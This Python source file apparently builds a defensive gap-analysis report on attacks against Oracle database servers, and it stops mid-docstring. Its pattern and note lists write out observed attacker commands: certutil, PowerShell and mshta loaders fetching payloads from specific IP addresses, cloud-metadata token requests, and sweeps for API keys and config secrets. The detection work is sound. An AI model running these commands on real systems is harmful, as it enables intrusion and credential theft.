"""
Build the Gap Analysis Report from a dataset written by analyze.py.

The report lists the intrusion-set servers that had no blocking hit in the window, split into those with a case
(a hit of severity 6 or higher, any rule) and those with no case.

Usage:
  py gap_report.py runs/2026-12-10T1500Z_2026-12-11T1500Z [--no-ai]

The not-blocked tables of the attack-stage sections (Getting in, Maintaining access, Escalating privileges, Moving laterally and Using the access) are checked the same way: ai_validate.py has Claude judge whether each
not-blocked command line really shows its family (exfiltration, credential dumping and so on) and writes
runs/<window>/access_validation.json. Lines it judges not to show the behavior are left out of the report and listed with
the reason in reports/access_removed.csv. --no-ai skips the request, reuses the earlier file, or removes nothing when there is none.

The data lake does not carry every block that LSP shows. Servers that LSP shows as blocked can be listed in
runs/<window>/lsp_blocked.txt, one machine ID per line (with or without dashes). The report treats them as blocked.
Any other text in the file, such as the counts LSP prints next to each ID, is ignored.

The report opens with a summary of the whole intrusion set: how many servers were attacked and blocked, the key
findings and the servers at each attack stage. Two tabs after the ransomware hosts, Tier 1 and Tier 2 - Unblocked Activity Hosts,
list every server where activity of that tier ran without being blocked, whether or not the server was blocked for something
else; the Tier 1 and Tier 2 pages list those servers too. After the servers without a block or a case, and the servers with
a case but no block, comes every server where ransomware was seen, blocked or not. The impact text of each stage comes from stage_impact.json, next to this script.

Output, in runs/<window>/reports/. Every file name starts with the day the window ends (Dec14_ for a window that ends on 14 December, UTC); the names below leave it off.
  report.md, report.html               the report (report.html is report.md rendered by md_to_html.py)
  no_block_endpoints.csv               Tier 1 and 2 unblocked servers, with or without a case, whether the customer
                                       has the MDR service, and every attacker command line, oldest first
  tier1_unblocked_activity_hosts.csv,  the servers of the two Unblocked Activity Hosts tabs, whether or not they were
  tier2_unblocked_activity_hosts.csv   blocked for something else: one row per unblocked command line, in full
  lsp_check.txt                        an LSP query over the unblocked servers, for events the data lake does not carry
  lsp_silent_check.txt                 an LSP query over the unblocked servers, for their silent (!s) detections only
  Gap Analysis Report - <day>.md       a short summary (summary_report.py): scope, then performance and breakdown tables
                                       for Initial Access and Impact
"""
import csv
import json
import re
import shutil
import subprocess
import sys
from collections import Counter, defaultdict
from datetime import datetime, timezone
UTC = timezone.utc
from pathlib import Path

import analyze as A
import classifier as C

csv.field_size_limit(2**31 - 1)
HERE = Path(__file__).resolve().parent

TOP_COMMANDS = 25
TOP_PATTERNS = 15
EXAMPLES_PER_PATTERN = 5
EVIDENCE_LINES = 8
EVIDENCE_CHARS = 400

# Long base64 runs (after normalise has turned their digit runs into #): commands that differ only in an encoded payload count as one evidence line.
BASE64 = re.compile(r"[a-z0-9+/=#]{40,}")

# Activity rows whose command_line is a description written by analyze.py, not a real command line: a recon burst,
# a dr_persist_22a hit, a rule hit. The report and the CSVs show command lines only, so these rows are left out; the
# families still appear in each server's family list.
NOT_COMMANDS = {"recon_burst", "dr_persist_22a", "rule_hit"}


def is_command(row):
    return row["family"] not in NOT_COMMANDS and bool(row["depth"])


def is_detection(row):
    """A detection that analyze.py added as an activity (its text starts with classifier.DETECTED). It is not a
    command line, so the command-line tables and CSVs leave it out; the family still counts for the server."""
    return not row["depth"] and row["command_line"].startswith(C.DETECTED)

# "cmd /c X" and the child process "X" are one action; strip the shell prefix to pair them up.
CMD_PREFIX = re.compile(r'^\s*"?(?:[a-z]:\\windows\\(?:system32|syswow64)\\)?cmd(?:\.exe)?"?\s+(?:cmd\s+)?(?:/[a-z]\s+)*/[cs]\s*')
# Random-looking tokens (letters mixed with digits), for the automatic pattern fallback.
MIXED_TOKEN = re.compile(r"\b(?=[a-z]*\d)(?=\d*[a-z])[a-z0-9]{5,}\b")
FINDSTR_WORDS = re.compile(r'"([^"]+)"')

# What a command line does. First match wins; matched against the lower-cased command with the shell prefix
# removed and any encoded payload decoded.
COMMAND_NOTES = [
    (r"^whoami$", "Prints the account the Oracle database process runs as. Exploit probes run it first; most of these are the child process of a probe wrapper listed under the patterns below."),
    (r"^whoami /all$", "Prints the worker account with its groups and privileges, to see whether it holds SeImpersonate (usable for potato privilege escalation) or admin rights."),
    (r"kb2345\.tmp", "Exploit probe: runs whoami and writes the answer to C:\\Windows\\Temp\\KB2345.tmp, a file named like a Windows update, for the attacker to read back through the web application."),
    (r"echo rce:&set /a", "Exploit probe: runs whoami, prints 'RCE:' and the result of a subtraction. The scanner looks for the computed number in the HTTP response to confirm code execution."),
    (r"^certutil\"? -urlcache\"? -split -f http://87\.118\.88\.159", "Downloads Chrome-1.exe from 87.118.88.159 and saves it in C:\\Windows\\Temp. This is the certutil child of the Chrome-1.exe loader command, which then starts the file."),
    (r"87\.118\.88\.159", "Loader: downloads Chrome-1.exe from 87.118.88.159 with certutil (its name broken up with quotes to hide it), saves it in C:\\Windows\\Temp and starts it. The arguments carry a Linux shell script that fetches and runs 'lake' from the same server."),
    (r"vmware\.exe.*-outfile v\.exe", "Loader: downloads vmware.exe from a public IP address into %TEMP% as v.exe and starts it (saps is Start-Process). The URL is built at run time so it does not appear as plain text."),
    (r"^type .*machine\.config", "Prints the .NET machine.config. It can hold the machineKey, which lets an attacker forge ViewState and run code, and connection strings."),
    (r"^type .*applicationhost\.config", "Prints the web server configuration: every site and its folder, app-pool identities and any stored credentials."),
    (r"^type .*web\.config", "Prints a web.config file, which holds connection strings, the machineKey and API keys."),
    (r"metadata\.google\.internal", "Asks the Google Cloud metadata service for the access token of the VM's service account."),
    (r"latest/api/token", "Requests an AWS IMDSv2 session token, which is needed before the instance's role credentials can be read."),
    (r"metadata/identity/oauth2", "Asks the Azure metadata service for a managed-identity token for Azure Resource Manager."),
    (r"iam/security-credentials", "Lists the AWS IAM role attached to the instance; reading that role's URL next returns its temporary access keys."),
    (r"get-childitem env:", "Prints every environment variable (decoded from -EncodedCommand). Environment variables often hold API keys and connection strings."),
    (r"/c:akia /c:sk-ant-", "Lists config and JSON files that contain an API key: AWS (AKIA), Anthropic (sk-ant-), OpenAI (sk-proj-), Google (AIza), Hugging Face (hf_), GitHub (ghp_) or Slack (xoxb-). This is the findstr started by the K1/HGKEY secret sweep."),
    (r"certutil.*149\.104\.111\.71", "Downloads nw.exe from 149.104.111.71 and saves it as C:\\Windows\\TEMP\\svchost.exe, a name chosen to look like a Windows process. Started by the 149.104.111.71 loader script."),
    (r"iex\(irm.*149\.104\.111\.", "Downloads a PowerShell script from 149.104.111.x and runs it in memory. The URL is built at run time ('http:{0}{0}...' -f [char]47 gives 'http://') so it does not appear as plain text."),
    (r"2\.57\.122\.129", "Runs a remote HTA (HTML application) from 2.57.122.129 with mshta, which executes its script."),
    (r"^ipconfig( /all)?$", "Prints the network configuration: addresses, gateways, DNS servers and domain."),
    (r"^systeminfo$", "Prints the OS version, installed patches, domain and hardware."),
    (r"^hostname$", "Prints the computer name."),
    (r"^netstat -ano$", "Lists network connections and listening ports with their process IDs."),
]
COMMAND_NOTE_RES = [(re.compile(p), d) for p, d in COMMAND_NOTES]

# Command-line templates for the known tool kits. First match wins; matched like COMMAND_NOTES.
PATTERNS = [
    ("cmd /c whoami&echo RCE:&set /a <random>-1", r"whoami&echo rce:&set /a \d+-1",
     "Exploit probe that proves code execution with arithmetic: the scanner checks the response for the computed number."),
    ('"cmd" /c (<command>) > %TEMP%\\o 2> %TEMP%\\e & echo NEMESIIS-END>>%TEMP%\\o', r"%temp%\\o 2> %temp%\\e",
     "NEMESIIS kit: runs a command, captures its output and errors in %TEMP%\\o and %TEMP%\\e, and appends an end marker so the web shell knows the output is complete."),
    ('"cmd" /c (<command>) > C:\\Windows\\TEMP\\o 2> C:\\Windows\\TEMP\\e & echo NEMESIIS-END>>C:\\Windows\\TEMP\\o', r"c:\\windows\\temp\\o 2> c:\\windows\\temp\\e",
     "NEMESIIS kit with its output files in C:\\Windows\\TEMP instead of %TEMP%: runs a command, captures its output and errors, and appends an end marker."),
    ("cmd /c del %TEMP%\\o & del %TEMP%\\e & <command> >> %TEMP%\\o 2>> %TEMP%\\e & echo ENDNMSS >> %TEMP%\\o", r"endnmss",
     "Variant of the NEMESIIS kit with the ENDNMSS end marker."),
    ("cmd /c (echo NEMESIIS<id>00&<command>&echo NEMESIIS<id>01&...) > C:\\Windows\\TEMP\\o_<id>.txt", r"nemesiis",
     "Other NEMESIIS kit forms: several commands separated by numbered markers, output written to one temp file."),
    ("cmd.exe /c echo HG<8 hex> && <command>", r"echo hg[0-9a-f]{8} &&",
     "HG-marker probe: prints a random marker before the command so the scanner can find the output in the response."),
    ("cmd.exe /c echo K1 && set | findstr ... & echo K2 && findstr /s ... AKIA sk-ant- ...", r"echo (k1|hgkey1) &&",
     "Secret sweep: searches environment variables and the web root for AWS, OpenAI, Anthropic, Google and other API keys, and lists .aws\\credentials files."),
    ("cmd /c echo NMT<id> & whoami & hostname & ver", r"echo nmt\d",
     "NMT-marker probe: prints a marker, then the account, computer name and Windows version."),
    ('"C:\\Windows\\System32\\cmd.exe" /cwhoami>C:\\Windows\\Temp\\k<4 hex>.txt', r"^whoami>c:\\windows\\temp\\k[0-9a-f]{4}\.txt",
     "Exploit probe: writes whoami output to a random file in C:\\Windows\\Temp for the attacker to read back."),
    ("cmd /c (<command>) >C:\\Windows\\TEMP\\n<8 random>.txt", r"\)\s*>c:\\windows\\temp\\n[a-z0-9]{8}\.txt",
     "Exploit kit: runs a command and writes its output to a random file in C:\\Windows\\TEMP for the attacker to read back."),
    ("cmd /c whoami > C:\\Windows\\Temp\\KB2345.tmp", r"kb2345\.tmp",
     "Exploit probe: writes whoami output to a file named like a Windows update."),
    ("certutil -urlcache -split -f http://87.118.88.159:8000/ssr/Chrome-1.exe C:\\Windows\\Temp\\Chrome-<n>.exe && start ... (lake script)", r"87\.118\.88\.159",
     "Loader: downloads Chrome-1.exe from 87.118.88.159 into C:\\Windows\\Temp and starts it, passing a Linux shell script that fetches and runs 'lake'."),
    ("powershell -c cd $env:temp;iwr ('http:{0}{0}<IP>{0}vmware.exe' -f [char]47) -outfile v.exe;saps ...", r"vmware\.exe.*-outfile v\.exe",
     "Loader: downloads vmware.exe from a public IP address into %TEMP% as v.exe and starts it."),
    ("cmd /c <recon command> > C:\\Windows\\Temp\\<file> or C:\\Users\\Public\\o", r"(whoami|ipconfig|netstat|systeminfo|hostname|tasklist)[^&|]{0,30}>>?\s*\S*(\\temp\\|\\public\\)",
     "Recon with output redirected to a file the attacker reads back through the web application."),
    ("curl.exe -s <cloud metadata URL>", r"169\.254\.169\.254|metadata\.google\.internal",
     "Cloud-metadata kit: asks the AWS, Azure and Google Cloud metadata services for the machine's access tokens and role credentials."),
    ('findstr /si /i /m "<secret words>" <config files>', r"^findstr .*(password|machinekey|secret|connectionstring|api|aws_)",
     "Searches config files for passwords, keys and connection strings and lists the files that contain them."),
    ("findstr /i /c:<site, bindingInformation or physicalPath> applicationHost.config", r"^findstr .*(<site |bindinginformation|physicalpath).*applicationhost\.config",
     "Reads the site list, bindings (host names and ports) and site folders from applicationHost.config, to find every site on the server and where its files are."),
    ("curl -o C:\\Windows\\Temp\\<random>.tmp http://<IP>/p.dat", r"curl\s+-o c:\\windows\\temp\\\S+\.tmp http://\S+/p\.dat",
     "Downloads p.dat from a public IP address into C:\\Windows\\Temp under a random .tmp name."),
    ("type <path>\\(web|machine|applicationHost).config", r"^type\s.*\.config",
     "Prints .NET config files, which hold connection strings, the machineKey and credentials."),
    ("whoami & hostname & ver & ipconfig | findstr IPv4 & for /f ... ('dir /s /b C:\\inetpub\\wwwroot\\web.config') do @type", r"dir /s /b .*web\.config",
     "Recon, then finds every web.config under the web root and prints it."),
    ("powershell -NoProfile -NonInteractive -EncodedCommand <Get-ChildItem Env: ...>", r"get-childitem env:",
     "Prints every environment variable (the command is hidden in -EncodedCommand)."),
    ("powershell iex(irm('http:{0}{0}149.104.111.x{0}x'-f[char]47))", r"149\.104\.111\.",
     "Loader: downloads and runs a script from 149.104.111.x with the URL built at run time."),
    ("mshta http://2.57.122.129:9099/inst<number>.hta", r"2\.57\.122\.129",
     "Loader: runs a remote HTA from 2.57.122.129."),
]
PATTERN_RES = [(t, re.compile(p), d) for t, p, d in PATTERNS]


def use_patterns(patterns):
    """Replace the built-in pattern list with one from a patterns file: a list of {template, pattern, note}, first
    match first."""
    global PATTERN_RES
    PATTERN_RES = [(p["template"], re.compile(p["pattern"]), p["note"]) for p in patterns]


def load_patterns(run, ask_claude=True):
    """Have ai_patterns.py write runs/<window>/patterns.json (a request to Claude, about a minute) and use it. With
    ask_claude False, or when the request fails, use the file from an earlier run if there is one, else the built-in
    list above."""
    path = run / "patterns.json"
    if ask_claude:
        print("Asking Claude for the patterns (ai_patterns.py) ...", flush=True)
        if subprocess.run([sys.executable, str(HERE / "ai_patterns.py"), str(run)]).returncode != 0:
            print("ai_patterns.py failed (output above).")
    if not path.exists():
        print(f"No {path.name}: using the built-in patterns.")
        return
    use_patterns(json.loads(path.read_text(encoding="utf-8"))["patterns"])
    print(f"Patterns: {path}")


def tier_key(family):
    """Sort order for families: Tier 1 first, families that set no tier last."""
    return (C.TIER.get(family) or 9, family)


def summary_key(cmd):
    """Lower-cased command without the cmd.exe /c prefix, spaces squeezed, encoded payload decoded."""
    return C.SPACE.sub(" ", CMD_PREFIX.sub("", C.decode_payloads(cmd))).strip()


def pattern_of(key):
    for template, rx, note in PATTERN_RES:
        if rx.search(key):
            return template, note
    shape = C.SPACE.sub(" ", C.NUM.sub("#", MIXED_TOKEN.sub("*", key))).strip()
    return shape, ""


def describe_command(key, families):
    for rx, note in COMMAND_NOTE_RES:
        if rx.search(key):
            return note
    if key.startswith("findstr"):
        words = FINDSTR_WORDS.findall(key)
        return f"Lists the files that contain any of these words: {words[0]}." if words else "Searches files for text."
    _, note = pattern_of(key)
    if note:
        return note
    # Otherwise explain the command's most serious families only, so a "downloaded and ran" line is not also
    # described as "no run of it was seen".
    best = min(tier_key(f) for f in families)[0]
    return " ".join(C.FAMILY_NOTES[f] for f in sorted(families) if (C.TIER.get(f) or 9) == best)


def cell(text):
    """A full command line as a markdown table cell."""
    return "`" + text.replace("`", "'").replace("|", "\\|") + "`"


def minute(text):
    """'2026-12-10 19:40:35' -> '2026-12-10 19:40'."""
    return text[:16]


def read_csv(path):
    with open(path, encoding="utf-8", newline="") as f:
        yield from csv.DictReader(f)


# --------------------------------------------------------------------------------------------------
def read_lsp_blocked(run):
    """Machine IDs (without dashes) of the servers that LSP shows as blocked, from runs/<window>/lsp_blocked.txt."""
    path = run / "lsp_blocked.txt"
    if not path.exists():
        return set()
    ids = (w.replace("-", "").lower() for w in path.read_text(encoding="utf-8").split())
    return {i for i in ids if re.fullmatch(r"[0-9a-f]{32}", i)}


def load(all_hosts, dataset, endpoints=None, first_rank=1):
    """The unblocked servers in report order, their activity rows, and their highest dr_persist_22a severity. With
    endpoints, the servers with those endpoint IDs instead, blocked or not, numbered from first_rank."""
    servers = {(h["customer_id"], h["endpoint_id"]): h for h in all_hosts
               if (h["blocked"] == "no" if endpoints is None else h["endpoint_id"] in endpoints)}
    activity = defaultdict(list)
    for row in read_csv(dataset / "activity.csv"):
        key = (row["customer_id"], row["endpoint_id"])
        if key in servers:
            activity[key].append(row)
    d22 = {}
    for row in read_csv(dataset / "hits.csv"):
        key = (row["customer_id"], row["endpoint_id"])
        if key in servers and A.rule_of(row) == "dr_persist_22a":
            d22[key] = max(d22.get(key, 0), int(row.get("ioc_severity") or 0))

    def rank(item):
        key, h = item
        fams = {r["family"] for r in activity[key]}
        tiered = [f for f in fams if C.TIER.get(f)]
        return (int(h["tier"]), -len(h["tier_families"].split(";")), -len(tiered), -len(activity[key]), h["hostname"].lower())

    ranked = [h for _, h in sorted(servers.items(), key=rank)]
    for i, h in enumerate(ranked, first_rank):
        key = (h["customer_id"], h["endpoint_id"])
        h["rank"] = i
        # The machine ID is the endpoint ID without dashes, as LSP shows it. The report uses it everywhere; each
        # server's details show it followed by "(MDR)" when the customer has the MDR service.
        h["machine_id"] = h["endpoint_id"].replace("-", "")
        h["machine_label"] = f"`{h['machine_id']}`" + (" (MDR)" if h.get("mdr") == "yes" else "")
        h["families"] = sorted({r["family"] for r in activity[key]}, key=tier_key)
        h["rows"] = sorted(activity[key], key=lambda r: r["time_utc"])
        h["d22"] = d22.get(key)
    return ranked


def evidence(h, limit=EVIDENCE_LINES):
    """Most serious distinct command lines first, one line each."""
    seen, out = set(), []
    for r in sorted(filter(is_command, h["rows"]), key=lambda r: (C.TIER.get(r["family"]) or 9, r["time_utc"])):
        norm = BASE64.sub("<base64>", C.normalise(r["command_line"]))
        if norm in seen:
            continue
        seen.add(norm)
        out.append((r["family"], minute(r["time_utc"]), r["command_line"][:EVIDENCE_CHARS]))
        if len(out) >= limit:
            break
    return out


# --------------------------------------------------------------------------------------------------
def count_commands(servers):
    """Each distinct command line run on these servers: who ran it, its families, the forms seen and the depths."""
    commands = defaultdict(lambda: {"customers": set(), "endpoints": set(), "families": set(), "forms": Counter(),
                                    "depths": defaultdict(set)})
    for h in servers:
        for r in h["rows"]:
            if not is_command(r):
                continue
            c = commands[summary_key(r["command_line"])]
            c["customers"].add(h["customer_id"])
            c["endpoints"].add(h["endpoint_id"])
            c["families"].add(r["family"])
            c["forms"][r["command_line"]] += 1
            c["depths"][int(r["depth"])].add(h["endpoint_id"])
    # Plain recon commands on their own (whoami, ipconfig and similar) are left out.
    commands = {k: c for k, c in commands.items() if c["families"] != {"recon"}}
    for c in commands.values():
        # Show the form the web shell sent: the longest one, which keeps the cmd.exe /c prefix.
        c["shown"] = max(c["forms"], key=lambda s: (len(s.strip()), c["forms"][s]))
    return commands


def command_table(commands, scope):
    lines = ["", f"## Most widely seen command lines {scope}", "",
             "A shell command (`cmd.exe /c X`) and the process it starts (`X`) count as one line. Plain recon commands "
             "on their own (whoami, ipconfig and similar) are left out. Depths under oracle.exe: 1 is a direct child of "
             "the Oracle database process, 2 a grandchild, and so on; the number in brackets is how many servers ran the command at "
             "that depth. A shell command and the process it starts show two depths. Depth 0 is a process CryptoGuard caught "
             "encrypting files that was not started under oracle.exe.", "",
             "| # | Endpoints | Customers | Depths under oracle.exe | Command line | What it does |", "|---|---|---|---|---|---|"]
    top = sorted(commands.items(), key=lambda kv: (-len(kv[1]["endpoints"]), -len(kv[1]["customers"]), kv[0]))
    for i, (key, c) in enumerate(top[:TOP_COMMANDS], 1):
        depths = ", ".join(f"{d} ({len(e)})" for d, e in sorted(c["depths"].items()))
        lines.append(f"| {i} | {len(c['endpoints'])} | {len(c['customers'])} | {depths} | {cell(c['shown'].strip())} | "
                     f"{describe_command(key, c['families'])} |")
    return lines


def server_entry(h, activity=None, label="Unblocked activity"):
    """One server's entry. With activity (a table of its families), the entry ends with that table; otherwise with its
    most serious command lines."""
    if h["d22"] is None:
        d22 = "not fired"
    else:
        d22 = f"{'yes' if h['d22'] >= A.CASE_SEVERITY else 'no'} (highest severity {h['d22']})"
    case = "yes: " + ", ".join(sorted(h["case_rules"].split(";"), key=str.lower)) if h["case_created"] == "yes" else "no"
    pools = ", ".join(h["app_pools"].split(";")[:3]) if h["app_pools"] else "unknown"
    lines = [f"#### {h['rank']}. {h['machine_id']} ({h['hostname'] or 'no hostname'}) ({h['tier_families'].replace(';', ', ')})", "",
             f"- Customer `{h['customer_id']}`, machine {h['machine_label']}, region {h['region']}",
             f"- App pools: {pools}",
             f"- Seen {minute(h['first_activity_utc'])} to {minute(h['last_activity_utc'])} UTC",
             f"- Families: {', '.join(h['families'])}",
             f"- dr_persist_22a at case-creating severity: {d22}",
             f"- Case created in the window: {case}"]
    if activity is not None:
        if h["blocked"] == "yes":
            lines.append(f"- Blocked in the window by: {h['block_rules'].replace(';', ', ') or 'LSP'}")
        if not activity:
            return lines + ["", f"{label}: none recorded.", ""]
        runs = "Unblocked runs" if label.startswith("Unblocked") else "Runs"
        lines += ["", f"{label}:", "", f"| Family | {runs} | Command line |", "|---|---|---|"]
        lines += [f"| {family_title(fam)} | {a['runs']} | {cell(a['line'][:EVIDENCE_CHARS])} |"
                  for fam, a in sorted(activity.items(), key=lambda kv: (C.TIER.get(kv[0]) or 9, -kv[1]["runs"], kv[0]))]
        return lines + [""]
    lines += ["", "Evidence:", ""]
    lines += [f"- `{t}` [{fam}] `{cmd.replace('`', chr(39))}`" for fam, t, cmd in evidence(h)]
    return lines + [""]


def pct(part, whole):
    return f"{round(100 * part / whole)}%" if whole else "-"


def stage_impact():
    """What each tier means for the customer, from stage_impact.json next to this script, as {tier: text}."""
    path = HERE / "stage_impact.json"
    return {int(t): text for t, text in json.loads(path.read_text(encoding="utf-8")).items()}


def cryptoguard_finding(rows, customers):
    """The key finding on CryptoGuard: on how many servers it stopped attacker code encrypting files after the web
    attack began; on how many of them that code was MSBuild running a project file from a staging folder (MSBuild runs
    the code a project file holds); and on how many of those the attacker's command that created a scheduled task
    for that folder is in the data. No finding when CryptoGuard caught nothing."""
    folder = re.compile(r"\\(?:programdata|users\\public|windows\\temp|temp|perflogs)\\([^\\\"]+)\\")
    caught = {}                                  # server -> its customer, for every server CryptoGuard caught
    msbuild = defaultdict(set)                   # server -> staging folders MSBuild ran a project file from
    tasks = defaultdict(list)                    # server -> its scheduled-task command lines
    for r in rows:
        key, text = r["endpoint_id"], r["command_line"].lower()
        if r["family"] == "ransomware" and not is_detection(r):
            caught[key] = r["customer_id"]
            if "msbuild" in text:
                msbuild[key].update(folder.findall(text))
        if r["family"] == "persistence" and "schtasks" in text:
            tasks[key].append(text)
    if not caught:
        return []
    via_task = [k for k, names in msbuild.items() if any(n in t for n in names for t in tasks[k])]
    return [f"- CryptoGuard stopped attacker code encrypting files on **{len(caught):,} servers** at "
            f"{len(set(caught.values())):,} customers after the Oracle compromise began. On {len(msbuild):,} of them the code "
            f"was MSBuild running a project file the attacker left in a staging folder; on {len(via_task):,} of those "
            "the attacker had created the scheduled task that runs it."]


def ransomware_hosts(all_hosts, rows, start, end, servers):
    """Every intrusion-set server where ransomware was seen, blocked or not: CryptoGuard caught a process encrypting
    files, Sophos detected a ransomware program, or a command staged ransomware (shadow copies or backups deleted, a
    ransom note). One row per server, a customer's servers together, the customer with the most servers first."""
    hosts = {h["endpoint_id"]: h for h in all_hosts}
    evidence, first = defaultdict(list), {}
    for r in rows:
        key = r["endpoint_id"]
        if r["family"] not in ("ransomware", "ransomware_staging") or key not in hosts:
            continue
        if r["family"] == "ransomware_staging":
            label = f"Staging: `{r['command_line'][:80]}`"
        elif is_detection(r):
            label = f"{r['command_line'][len(C.DETECTED):].split()[0]} detected"
        else:
            label = "CryptoGuard stopped encryption"
        if label not in evidence[key]:
            evidence[key].append(label)
        first[key] = min(first.get(key, r["time_utc"]), r["time_utc"])
    by_customer = defaultdict(list)
    for key in evidence:
        by_customer[hosts[key]["customer_id"]].append(hosts[key])
    lines = ["", f"## Ransomware hosts, {start} to {end} UTC", ""]
    if not evidence:
        return lines + ["No ransomware was seen on any intrusion-set server in the window."]
    lines += [f"{len(evidence)} servers at {len(by_customer)} customers where ransomware was seen after the Oracle compromise "
              "began: CryptoGuard caught a process encrypting files, Sophos detected a ransomware program, or a command "
              "staged ransomware. Every intrusion-set server is listed, blocked or not. A customer's servers are "
              "together under its ID, the customer with the most servers first. License is MDR when the customer has the MDR "
              "service.", "",
              "| Customer ID | Machine ID | License | Hostname | Tier | Blocked | Case | First seen (UTC) | Evidence |",
              "|---|---|---|---|---|---|---|---|---|"]
    order = []
    for cust, hs in sorted(by_customer.items(), key=lambda kv: (-len(kv[1]), kv[0])):
        for i, h in enumerate(sorted(hs, key=lambda h: h["hostname"].lower())):
            key = h["endpoint_id"]
            order.append(key)
            # The customer ID shows once, on its first server.
            lines.append(f"| {f'`{cust}`' if i == 0 else ''} | `{key.replace('-', '')}` | {'MDR' if h.get('mdr') == 'yes' else ''} | "
                         f"{h['hostname']} | {h['tier']} | {h['blocked']} | {h['case_created']} | {first[key][:16]} | "
                         f"{'; '.join(evidence[key])} |")
    return lines + server_details([servers[k] for k in order if k in servers], activity_of, "Activity")


def summary(all_hosts, rows, impact):
    """The opening summary of the whole intrusion set: four headline numbers, the key findings and the servers at
    each attack stage, each stage split by protection. md_to_html.py draws the headline numbers as tiles and the
    stage table with a tier label and a protection bar."""
    customers = lambda hs: len({h["customer_id"] for h in hs})
    at_tier = lambda t: [h for h in all_hosts if int(h["tier"]) == t]
    blocked = [h for h in all_hosts if h["blocked"] == "yes"]
    # Tier 1 and 2 servers with no block: Tier 3 servers were only probed, so they are not counted here.
    open_ = [h for h in all_hosts if h["blocked"] == "no" and int(h["tier"]) in (1, 2)]
    gap = [h for h in open_ if h["case_created"] == "no"]
    # Every server with an activity, command line or not. A rule hit is our detection, not an attacker activity.
    families = defaultdict(list)
    for h in all_hosts:
        for f in h["all_families"].split(";"):
            if C.TIER.get(f) and f != "rule_hit":
                families[f].append(h)
    widest = {t: max(sorted(f for f in families if C.TIER[f] == t), key=lambda f: len(families[f]), default=None)
              for t in (1, 2)}
    lines = ["## Summary", "",
             "| Servers attacked | Saw at least 1 block | Tier 1 or 2, no block | Tier 1 or 2, no block and no case |",
             "|--:|--:|--:|--:|",
             f"| {len(all_hosts):,} at {customers(all_hosts):,} customers | {pct(len(blocked), len(all_hosts))} "
             f"({len(blocked):,} servers) | {len(open_):,} at {customers(open_):,} customers | {len(gap):,} |", "",
             "### Key findings", "",
             f"- Attackers ran commands through the Oracle database server on **{len(all_hosts):,} Oracle database servers** at "
             f"{customers(all_hosts):,} customers.",
             f"- They ran their own code, planted a web shell / OS command injection / OS command injection, went after secrets, took data or hijacked the server on "
             f"**{len(at_tier(1)):,} servers** (Tier 1), and gained a foothold, escalated privileges or evaded defenses "
             f"on **{len(at_tier(2)):,} more** (Tier 2).",
             f"- **{pct(len(blocked), len(all_hosts))}** of the attacked servers saw at least 1 block; "
             f"**{len(open_):,} Tier 1 or 2 servers** at {customers(open_):,} customers saw none.",
             f"- **{len(gap):,} Tier 1 or 2 servers** saw no block, and no case was raised for them."]
    if widest[1] and widest[2]:
        f1, f2 = widest[1], widest[2]
        lines.append(f"- The most widespread activities were {C.activity_phrase(f1)} at Tier 1 "
                     f"({len(families[f1]):,} servers) and {C.activity_phrase(f2)} at Tier 2 "
                     f"({len(families[f2]):,} servers).")
    lines += cryptoguard_finding(rows, customers)

    # Each stage's servers by protection: a share of the stage with the server count after it. The three shares add
    # up to every server in the stage.
    share = lambda part, whole: f"{pct(len(part), len(whole))} ({len(part):,})"
    lines += ["", "## Servers by attack stage", "",
              "Each server counts once, at the furthest stage the attacker reached. Block and case are counted per server.",
              "", "| Stage | Impact | Servers | Saw at least 1 block | No block, case raised | No block, no case |",
              "|---|---|--:|--:|--:|--:|"]
    for t, name in C.TIER_NAMES.items():
        tier = at_tier(t)
        hit = [h for h in tier if h["blocked"] == "yes"]
        case_only = [h for h in tier if h["blocked"] == "no" and h["case_created"] == "yes"]
        neither = [h for h in tier if h["blocked"] == "no" and h["case_created"] == "no"]
        lines.append(f"| Tier {t}: {name} | {impact[t]} | {len(tier):,} | {share(hit, tier)} | "
                     f"{share(case_only, tier)} | {share(neither, tier)} |")
    return lines + [""]


def activity_of(h):
    """The Tier 1 and 2 activity of a server by family: how many runs it was (a run is one command line in one minute,
    a shell command and the process it starts together) and the command line seen most. Detections added as activities
    (Sophos detected X) count too, with their text as the line."""
    per = {}
    for r in h["rows"]:
        if C.TIER.get(r["family"]) not in (1, 2) or not (is_command(r) or is_detection(r)):
            continue
        mine = per.setdefault(r["family"], {"runs": set(), "lines": Counter()})
        mine["runs"].add((C.normalise(summary_key(r["command_line"])), minute(r["time_utc"])))
        mine["lines"][r["command_line"].strip()] += 1
    return {fam: {"runs": len(d["runs"]), "line": max(d["lines"], key=lambda s: (d["lines"][s], len(s)))}
            for fam, d in per.items()}


def server_details(servers, activity_for, label):
    """One entry per server, in the order of the list above it: its details and a table of its activity."""
    lines = ["", "### Server details", ""]
    for h in servers:
        lines += server_entry(h, activity_for(h), label)
    return lines


def server_table(ranked, case, start, end):
    """The Tier 1 and 2 servers with no block, one row per server: those with no case when case is "no", those
    with a case when case is "yes". A customer's servers are together, and customers are ordered by their
    highest-ranked server."""
    servers = [h for h in ranked if int(h["tier"]) in (1, 2) and h["case_created"] == case]
    by_customer = defaultdict(list)
    for h in servers:
        by_customer[h["customer_id"]].append(h)
    if case == "no":
        title = "Servers without a block or a case"
        what = (f"with no block and no case-creating hit (severity {A.CASE_SEVERITY} or higher, any rule) between "
                f"{start} and {end} UTC. A case before or after that period is not checked.")
        head, extra = ["Customer ID", "Machine ID", "License", "Hostname", "Tier"], lambda h: []
    else:
        title = "Servers with a case but no block"
        what = (f"with no block but with a case-creating hit (severity {A.CASE_SEVERITY} or higher) between {start} "
                f"and {end} UTC. Case rules are the rules whose hits created the case.")
        head = ["Customer ID", "Machine ID", "License", "Hostname", "Tier", "Case rules"]
        extra = lambda h: [h["case_rules"].replace(";", ", ")]
    lines = ["", f"## {title}, {start} to {end} UTC (Tier 1 and 2)", "",
             f"{len(servers)} servers at {len(by_customer)} customers {what} One row per server; a customer's servers "
             f"are together, and customers are ordered by their highest-ranked server. License is MDR when the "
             f"customer has the MDR service.", "",
             "| " + " | ".join(head) + " |", "|" + "---|" * len(head)]
    for cust, hs in by_customer.items():
        for h in hs:
            cells = [f"`{cust}`", f"`{h['machine_id']}`", "MDR" if h.get("mdr") == "yes" else "", h["hostname"],
                     h["tier"], *extra(h)]
            lines.append("| " + " | ".join(cells) + " |")
    return lines + server_details([h for hs in by_customer.values() for h in hs], activity_of, "Activity")


def family_title(family):
    """A family's name as the section headings show it: payload_download becomes Payload Download."""
    return C.activity_phrase(family).title().replace("oracle.exe", "oracle.exe").replace("-And-", "-and-")


def unblocked_activity(run):
    """Where Tier 1 and Tier 2 activity ran without being blocked, whether or not the server was blocked for something
